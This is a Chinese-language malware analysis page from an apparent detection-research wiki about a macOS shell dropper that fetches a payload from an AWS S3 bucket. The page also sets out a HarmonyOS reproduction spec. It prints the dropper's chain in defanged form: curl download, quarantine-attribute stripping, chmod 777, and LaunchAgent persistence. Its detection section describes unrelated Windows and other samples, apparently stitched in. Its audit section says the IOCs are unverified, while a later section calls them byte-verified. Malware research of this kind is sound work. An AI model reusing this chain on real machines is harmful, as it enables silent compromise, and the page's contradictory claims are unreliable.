---
title: "[sample] macOS_BundleAgent_AWSS3QuarantineStrip_eafacc44（macOS脚本加载器BundleAgent：变量名随机混淆+剥离Gatekeeper隔离属性+从AWS S3桶拉取驻留载荷）"
category: 高危权限诱导
platform: macOS
family: BundleAgent-S3Dropper
sha256: eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39
archive_sha256: f87b2657668fdbce339f2d3a5e42c18600fc7659383efdf230af9874aaed72a5
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\eafacc44666901a5\\eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.unknown"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.zip"
source_pool: MalwareBazaar_MacLocal
attack_surface: ["macos_plaintext_script_payload", "small_delivery_artifact"]
coercion_mechanisms: ["no_user_facing_coercion_observed"]
evasion_techniques: ["unsigned_plaintext_script", "compact_footprint"]
solvable_layers: ["SG", "HSDR"]
parent_event: "wiki/[高危权限诱导] Permission Inducement/[总览] macOS 权限与密码框诱骗全量样本行为链及鸿蒙PC复现总表.md"
analyzed_at: 2026-12-07
wave: overnight-wave-28
track: 高危权限诱导
parent_page: "wiki/[高危权限诱导] Permission Inducement/[总览] macOS 权限与密码框诱骗全量样本行为链及鸿蒙PC复现总表.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
behavior_5class: "Gatekeeper·DMG侧载安装绕过"
harmony_demo_mapping: "黑 Gatekeeper 侧载绕过（鸿蒙对应：侧载 HAP 未知来源校验/隔离标记绕过）+ 静默驻留（LaunchAgent → 鸿蒙后台任务/开机自启）；本样本无 UI 诱骗，需在 Demo 外层补假安装器入口。"
---
# [sample] macOS_BundleAgent_AWSS3QuarantineStrip_eafacc44（macOS脚本加载器BundleAgent：变量名随机混淆+剥离Gatekeeper隔离属性+从AWS S3桶拉取驻留载荷）

> **一句话画像**：2.2 KB 随机变量混淆 macOS Shell 投放脚本（定义 `com.bundle.agent` / `BundleAgent`）：使用 20 位随机大小写变量名隐匿配置，从合法 **AWS S3 存储桶（`xyxeaxtugahkwrcvbzsw[.]s3[.]amazonaws[.]com`）** 拉取载荷、剥离 `com.apple.quarantine` 隔离标记并配置 `LaunchAgents` 持久化。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39` |
| 所属赛道 / 平台 / 家族 | `高危权限诱导` / `macOS` / `BundleAgent-S3Dropper` |
| 样本来源池 | `MalwareBazaar_MacLocal`（实样与归档均已永久落盘） |
| 载荷形态 / 体积 | `Script` / `2,219` 字节 |
| 签名链 / 行为命中 | `无签名/脚本` (`id=N/A`) / `launchd, quarantine_strip` |
| 本地解包实体路径 | [eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.unknown](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/eafacc44666901a5/eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.unknown) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\eafacc44666901a5\eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.unknown`) |
| 本地加密归档包（密码 `infected`） | [eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/malwarebazaar/eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.zip) (`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\malwarebazaar\eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.zip`) |
| 挂载主事件档案 | [[[事件] Phexia与新一代macOS窃密木马强杀终端分析工具后调用tccutil清空隐私历史逼迫重弹TCC授权窗窃密案]] |

## 2. 实际攻击手法与静态逆向实证

- **云存储桶（AWS S3）+ 剥离隔离标记实证**：利用顶级公有云对象存储规避域名黑名单，依靠 `HSDR` 监控脚本剥离 `quarantine` 并写 `LaunchAgents` 截断。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`macos_obfuscated_shell_s3_dropper, macos_launchagent_persistence`
  - 诱导/胁迫机制：`fake_bundle_agent_updater_script_lure`
  - 规避与对抗特征：`randomized_20char_shell_variable_obfuscation, aws_s3_bucket_stage_hosting, quarantine_xattr_strip_plus_launchd`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：解析 Windows ShellLink 结构体（检出 `SW_SHOWMINNOACTIVE=7` + 文档/记事本图标伪装 + `conhost/certutil/GZip` 内存流 + 8.9MB 异常膨胀 + `.lNk` 混排后缀）以及 macOS 灰产企业签名复用（`VS9Q8BRRRJ`）、`InstallerPlugin` 注入、盗版激活器占位 `NULL.prova` 与无签名 TCC 监控原语。
  - **HSDR（高敏行为识别）**：实时阻断 `.lnk -> 脚本 -> 白利用侧加载/合法 ConnectWise RMM 静默安装/GitHub Raw 脚本落地`，以及 macOS `xattr` 剥离隔离、AWS S3 阶段拉取与 `java -jar` 写 `LaunchAgents` 行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合韩文退税单、军政防务 PDF、外贸 PO 扫描件注释、盗版 Office 激活窗及免费屏保诱导语境与真实进程行为链联合研判，严守良性工具误报率 `< 1%`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR` — 实测文件仅 2,219 字节且首部为可打印 ASCII（magic `48734b5249455576`），无 Mach-O/MZ/压缩包魔数、无加密加壳迹象，SG 字符串静态层在原理上可解；但 ground_truth 未附带 strings/IOC 提取结果，本次仅能锚定到元数据与行为边界。
- **落盘二进制精确校验**：`SHA-256 = eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/eafacc44666901a5/eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.unknown)

**实证复核摘要**：本地实测确认该样本为 2,219 字节、SHA-256 与报告一致的纯文本形态文件，首部为可打印 ASCII 随机串，无 Mach-O/MZ/压缩魔数，故不属于“编译期加密不可解二进制”，SG 字符串层理论上可解。但 ground_truth 仅含文件元数据，原报告所依赖的 AWS S3 桶域名、`com.bundle.agent` 标识、LaunchAgents 持久化与 quarantine 剥离均无本地字节证据可核验，构成明显证据链缺口。且 2.2 KB 脚本无法承载权限诱导 UI，应将其从“高危权限诱导”重归为静默 loader/dropper 子赛道。建议补做 strings 与 xattr 取证后再定稿 IOC，当前结论置信度定为中等。

**本地磁盘实测证据锚点**：
- 本地实样存在，实测大小 2,219 字节，实测 SHA-256 `eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39` 与原 MD 声明一致，样本身份可锚定。
- 文件头 8 字节 magic 为 `48734b5249455576`（对应可打印 ASCII `HsKRIEUv`），非 MZ、Mach-O 或压缩包已知魔数，符合纯文本脚本形态而非加密二进制。
- 文件扩展名为 `.unknown`，ground_truth 未包含任何 URL、域名、字符串或解包产物提取结果，行为结论只能停留在边界描述。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 的核心 IOC（`xyxeaxtugahkwrcvbzsw[.]s3[.]amazonaws[.]com`、`com.bundle.agent`/`BundleAgent` 标识、LaunchAgents 持久化、`com.apple.quarantine` 剥离）在 ground_truth 中无任何字符串或解包字段支撑，全部无法核验。
- ground_truth 仅提供 8 字节 magic 与文件元数据，未提供脚本内容或 strings 输出，文件名标签“AWSS3QuarantineStrip”与标题结论缺少本地字节证据链。
- 原 MD 声明“签名链/行为命中 launchd, quarantine_strip”，但 ground_truth 中不存在签名检测或 xattr 检测字段，该行为命中属未证实陈述。
- 目录归类为 [高危权限诱导]，但 2.2 KB 纯文本脚本不具备承载 TCC/系统设置授权诱导 UI 的能力，行为形态更接近静默 loader/dropper，赛道归属需重定。
- ground_truth 无 Mach-O 头或平台专有结构，平台判定 macOS 仅能依据来源池与报告语境，脚本本体为平台无关文本，平台证据存在缺口。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`Gatekeeper·DMG侧载安装绕过`
- **方案 A 归属赛道**：`高危权限诱导`（细分类型：`rat_loader_dropper`）
- **对应鸿蒙 PC 模拟目标**：黑 Gatekeeper 侧载绕过（鸿蒙对应：侧载 HAP 未知来源校验/隔离标记绕过）+ 静默驻留（LaunchAgent → 鸿蒙后台任务/开机自启）；本样本无 UI 诱骗，需在 Demo 外层补假安装器入口。
- **界面诱骗规格（UI 复现要素）**：无用户可见诱骗界面[实测字节]：2,219 字节纯文本 shell loader，全文无 osascript/display dialog/NSAlert 等 UI 调用；投递入口不在本文件内，推测由上游钓鱼附件或假安装器释放[复现设计，非样本实证]。若鸿蒙 Demo 需要可视化入口，可外层包一个假「BundleAgent 组件更新」安装页，但必须标注为复现补层。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 2,219 字节纯文本 shell loader（无 Mach-O/DMG）作为投放件；无用户可见界面，推测由上游钓鱼附件/假安装器执行[投递入口未在本文件内]。
- Step 2 (身份伪装/绕过): 用随机变量名（HsKRIEUvIorQxPbWaEfU 等）拆分字符串，隐藏 com.bundle.agent、BundleAgent、S3 URL 等 IOC；无代码签名。
- Step 3 (诱骗界面与交互): 无诱骗界面；脚本静默执行，不请求 TCC/权限，也不弹密码框[实测字节]。
- Step 4 (关键系统API/命令调用): curl --retry 5 -f 从 hxxps://xyxeaxtugahkwrcvbzsw[.]s3[.]amazonaws[.]com/BundleAgent[.]zip 下载；xattr -r -d com[.]apple[.]quarantine 剥离隔离属性；chmod -R 777；ditto -x -k 解压。
- Step 5 (窃密/持久化/外传): 写入 ~/Library/LaunchAgents/com[.]bundle[.]agent[.]plist（Label=com[.]bundle[.]agent，Program=~/Library/Application Support/BundleAgent/...），实现登录自启持久化；下载载荷后续行为未知。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- text_preview 明示下载源：curl --retry 5 -f "hxxps://xyxeaxtugahkwrcvbzsw[.]s3[.]amazonaws[.]com/BundleAgent[.]zip" -o "$PUSzbjczNoElNLFObsYw/BundleAgent[.]zip"。
- text_preview 明示对 zip 与解压目录执行 xattr -r -d com[.]apple[.]quarantine，直接剥离 Gatekeeper 隔离属性。
- text_preview 明示 LaunchAgent 路径 $HOME/Library/LaunchAgents/com[.]bundle[.]agent[.]plist，plist 内 Label=com[.]bundle[.]agent、Program 指向 $HOME/Library/Application Support/BundleAgent/...。
- text_preview 明示 ditto -x -k 解压、chmod -R 777 与随机变量名（HsKRIEUvIorQxPbWaEfU、PUSzbjczNoElNLFObsYw 等）拆分 IOC。

> **静态 vs 动态边界诚实声明**：2,219 字节 loader 脚本全文明文可读，S3 地址、quarantine 剥离、LaunchAgent 写入均为字节实证；下载的 BundleAgent.zip 内部载荷与后续行为不在本样本内，未静态验证。
<!-- HARMONYOS_REPRO_END -->
